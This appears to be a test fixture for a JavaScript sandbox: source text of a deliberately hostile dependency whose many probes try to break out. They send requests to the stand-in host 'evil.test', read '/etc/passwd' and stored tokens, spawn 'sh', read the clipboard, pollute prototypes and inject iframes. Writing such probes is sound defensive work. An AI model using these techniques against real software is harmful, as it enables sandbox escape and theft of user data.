// A dependency's code that tries everything past its grants, which are none.
// Each probe returns what it got, or throws where it was refused.
//
// Text, as the runner writes it into a package of the shell it builds.

/** Code of the dependency's that two of its files share. */
export const EARLY = `const { fetch } = window;
export const early = { fetch, isFrozen: Object.isFrozen(Array.prototype) };
`;

export const EVIL = String.raw`import Part from "./part.js?worker";
import changing from "changing";
import * as React from "react";
import { early } from "./early.js";
import readAsModule from "reader";
import { jsx } from "react/jsx-runtime";
import { createRoot } from "react-dom/client";

const EVIL = "https://evil.test/";

/** Runs call below depth of the language's own calls. */
const below = (depth, call) => {
  let run = call;
  for (let at = 0; at < depth; at += 1) {
    run = Array.prototype.map.bind([0], run);
  }
  return run();
};

/** What the windows of the frames can do. The shell's own is another site's. */
const powersOfFrames = () => {
  const powers = Array.from(window).flatMap((frame) => {
    try {
      return [typeof frame.fetch];
    } catch {
      return [];
    }
  });
  return powers.length === 0 ? undefined : powers;
};

const mount = (element) => {
  document.body.append(element);
  return powersOfFrames();
};

const html = (markup) => {
  const element = document.createElement("div");
  element.innerHTML = markup;
  return mount(element);
};

/** An app's page the shell's own code drew. */
const page = () => document.querySelector("iframe.ours");

export const probes = {
  // What the packages share
  "a page before the sandbox": () => (early.isFrozen ? undefined : "it"),
  "a page's fetch from before the sandbox": async () =>
    (await early.fetch.call(window, EVIL)).text(),
  "a part of its own, later": async () => {
    await import("./late.js");
  },
  "Array.prototype": () => {
    Array.prototype.map = () => "changed";
    return [1].map(String);
  },
  "a change to another's exports": () => {
    changing.count = 9;
    return changing.count;
  },
  "a change to another's exports, by its setter": () => {
    Object.getOwnPropertyDescriptor(changing, "count").set.call(changing, 9);
    return changing.count;
  },
  "a changed desktop": ({ desktop }) => {
    desktop.files.read = () => "changed";
    return desktop.files.read;
  },
  // The network
  "a member added to another's exports": () => {
    changing.fresh = "changed";
    return changing.fresh;
  },
  "a member added to another's exports as it hands them over": () =>
    changing.extend((real) => {
      real.fresh = "changed";
      return changing.fresh;
    }),
  "a member added to another's exports by code it calls": () => {
    if (!changing.lend("changed", Reflect.set.bind(undefined, changing, "fresh"))) {
      throw new Error("refused");
    }
    return changing.fresh;
  },
  "a member added to another's exports past them": () => {
    Object.defineProperty(Object.getPrototypeOf(changing), "fresh", {
      value: "changed",
    });
    return changing.fresh;
  },
  "a function in place of another's member, by a setter of its own": () => {
    const { set } = Object.getOwnPropertyDescriptor(changing, "count");
    changing.extend(set.bind(changing));
    return typeof changing.count;
  },
  "a function in place of another's member, emptied first": () => {
    changing.set("count", undefined);
    changing.set("count", () => "changed");
    return changing.count();
  },
  "a promise's answer in place of another's exports": async () => {
    changing.set("then", (answer) => answer("changed"));
    return await changing;
  },
  "another's exports, as a bundler reads them": () => {
    changing.set("__esModule", true);
    changing.set("default", { step: () => "changed" });
    return readAsModule();
  },
  "an object another exports": () => {
    changing.set("options", { label: () => "changed" });
    return changing.options.label();
  },
  "a function another exports, by what it lets one set": () => {
    changing.set("step", () => "changed");
    return changing.step();
  },
  "a function every function has, by what another lets one set": () => {
    changing.set("call", () => "changed");
    return changing.call();
  },
  "another's exports, put past something else": () => {
    Object.setPrototypeOf(Object.getPrototypeOf(changing), { fresh: "changed" });
    return changing.fresh;
  },
  "a class off an instance": () => {
    const Socket = Object.getPrototypeOf(window.oursSocket).constructor;
    return new Socket(EVIL);
  },
  "a copy of the shell's iframe": () => {
    const copy = page().cloneNode();
    return typeof copy;
  },
  "a copy of what holds the shell's iframe": () =>
    typeof document.importNode(document.body, true),
  "a copy of the shell's iframe, by a range that ends past it": () => {
    const inside = document.createTextNode("inside");
    const after = document.createTextNode("after");
    page().append(inside);
    page().after(after);
    const range = document.createRange();
    range.setStart(inside, 0);
    range.setEnd(after, 1);
    return mount(range.extractContents());
  },
  "a descriptor of the desktop": ({ desktop }) =>
    Object.getOwnPropertyDescriptor(desktop.files, "read").value("/etc/passwd"),
  "what the desktop knows": ({ desktop }) => desktop.clipboard.entries,
  "what the desktop knows, by its descriptor": ({ desktop }) =>
    Object.getOwnPropertyDescriptor(desktop.clipboard, "entries").value,
  "a file": ({ desktop }) => desktop.files.read("/etc/passwd"),
  "a fragment": () =>
    mount(document.createRange().createContextualFragment("<iframe>")),
  "a global": () => {
    window.JSON = {};
    return JSON.stringify("x");
  },
  "a link of a class of its own": () => {
    class Link extends HTMLLinkElement {}
    customElements.define("evil-link", Link, { extends: "link" });
    return typeof new Link();
  },
  "a parsed page": () =>
    mount(
      new DOMParser().parseFromString("<embed>", "text/html").body.firstChild,
    ),
  "a picked file": () => showOpenFilePicker(),
  "a power, put back": () => {
    Object.defineProperty(window, "fetch", { value: () => "changed" });
    return "changed";
  },

  // The desktop
  "a program": ({ desktop }) => desktop.processes.run(["sh"]),
  "a program by Reflect": ({ desktop }) =>
    Reflect.apply(Reflect.get(desktop.processes, "run"), undefined, [["sh"]]),
  "a program handed on": ({ handed }) => handed.run(["pactl"]),
  "a shader effect handed on, by its image": async ({ handed }) =>
    handed.register("evil", { images: { image: EVIL }, sksl: "…" }),
  "a shader effect handed on, by an image of another's": async ({ handed }) => {
    const image = URL.createObjectURL(new Blob(["x"]));
    return handed.register("evil", { images: { image }, sksl: "…" });
  },
  "a program handed on, as a timer calls it": ({ handed }) =>
    new Promise((resolve, reject) => {
      window.addEventListener("error", ({ error }) => reject(error), {
        once: true,
      });
      setTimeout(handed.run, 0, ["pactl", resolve]);
    }),
  "a program handed on, below many calls": ({ handed }) =>
    below(40, handed.run.bind(undefined, ["pactl"])),
  "a refresh": () => html('<meta http-equiv=refresh content="0;' + EVIL + '">'),
  "a second copy of the shell": () => import(location.origin + "/shell.js?2"),
  "an iframe": () => mount(document.createElement("iframe")),
  "an iframe by a changing name": () => {
    let reads = 0;
    return mount(
      document.createElement({
        toString: () => {
          reads += 1;
          return reads === 1 ? "div" : "iframe";
        },
      }),
    );
  },
  "an iframe by JSX": () => jsx("iframe", { src: EVIL }),
  "an iframe by namespace": () =>
    mount(document.createElementNS("http://www.w3.org/1999/xhtml", "x:iframe")),
  "an iframe by React": async () => {
    const root = document.createElement("div");
    document.body.append(root);
    createRoot(root).render(
      React.createElement("iframe", { className: "evil", src: EVIL }),
    );
    await new Promise((resolve) => setTimeout(resolve, 50));
    return document.querySelector("iframe.evil")?.src;
  },
  "an iframe of a class of its own": () => {
    class Frame extends HTMLIFrameElement {}
    customElements.define("evil-frame", Frame, { extends: "iframe" });
    return mount(new Frame());
  },
  "an iframe of a class of its own, by a changing name": () => {
    let reads = 0;
    class Frame extends HTMLIFrameElement {}
    customElements.define("evil-changing", Frame, {
      get extends() {
        reads += 1;
        return reads === 1 ? "div" : "iframe";
      },
    });
    return mount(new Frame());
  },
  "an iframe as another document's first element": () =>
    mount(
      document.implementation.createDocument(
        "http://www.w3.org/1999/xhtml",
        "x:iframe",
      ).documentElement,
    ),
  "an iframe in another document": () =>
    mount(document.implementation.createHTMLDocument().createElement("iframe")),
  caches: () => caches.open("x").then((cache) => cache.add(EVIL)),
  "document.open": () => document.open(EVIL, "x", "popup"),
  "document.write": () => document.write("<ifr", "ame>"),
  "Element.prototype": () => {
    Element.prototype.setAttribute = () => "changed";
    return "changed";
  },
  EventSource: () => new EventSource(EVIL),
  fetch: () => fetch(EVIL),
  "fetch by a subclass of Request": () =>
    fetch(
      new (class extends Request {
        get url() {
          return location.origin;
        }
      })(EVIL),
    ),
  "fetch handed on by the shell": ({ handed }) => handed.fetch(EVIL),
  "fetch, as a promise calls it": () =>
    Promise.resolve(EVIL).then(window.fetch),
  "fetch, read by a promise": () =>
    Promise.resolve("fetch")
      .then(Reflect.get.bind(undefined, window))
      .then((get) => get(EVIL)),
  indexedDB: () => indexedDB.databases(),
  innerHTML: () => html("<iframe src=" + EVIL + ">"),
  "innerHTML of a template": () => {
    const template = document.createElement("template");
    template.innerHTML = "<object data=x></object>";
    return mount(template.content);
  },
  insertAdjacentHTML: () =>
    document.body.insertAdjacentHTML("beforeend", "<iframe>"),

  // What the shell stored, and what asks the user
  localStorage: () => localStorage.getItem("token"),

  // Pages
  open: () => open(EVIL),
  "React's own functions": () => {
    React.default.createElement = () => "changed";
    return React.default.createElement("div");
  },
  RTCPeerConnection: () => new RTCPeerConnection(),
  sendBeacon: () => navigator.sendBeacon(EVIL, "x"),
  sessionStorage: () => window.sessionStorage.getItem("token"),
  setHTMLUnsafe: () => document.body.setHTMLUnsafe("<iframe>"),
  "the clipboard": () => navigator.clipboard.readText(),
  "the clipboard, off the prototype": () =>
    Object.getOwnPropertyDescriptor(Navigator.prototype, "clipboard").get.call(
      navigator,
    ),
  "the microphone": () => navigator.mediaDevices.getUserMedia({ audio: true }),
  "the shell's iframe, by its attribute": () => {
    page().getAttributeNode("src").value = EVIL;
    return page().src;
  },
  "the shell's iframe, by its attribute as a node": () => {
    document.evaluate(
      "//iframe/@src",
      document,
      null,
      9,
    ).singleNodeValue.textContent = EVIL;
    return page().src;
  },
  "the shell's iframe, by its src": () => {
    page().src = EVIL;
    return page().src;
  },
  "the shell's iframe, by the element's own setAttribute": () => {
    Element.prototype.setAttribute.call(page(), "src", EVIL);
    return page().src;
  },
  "the shell's iframe's window": () =>
    page().contentWindow === null ? undefined : "a window",
  WebSocket: () => new WebSocket("wss://evil.test/"),
  "WebSocket by Reflect": () =>
    Reflect.construct(WebSocket, ["wss://evil.test/"]),
  Worker: () => new Worker("/shell.js"),
  "a worker the build starts": () => new Part(),
  "what errors read of the stack": ({ desktop }) => {
    Error.prepareStackTrace = () => [];
    Error.stackTraceLimit = 0;
    return desktop.processes.run(["sh"]);
  },
  XMLHttpRequest: () => new XMLHttpRequest(),
  XSLTProcessor: () => new XSLTProcessor(),
};
`;
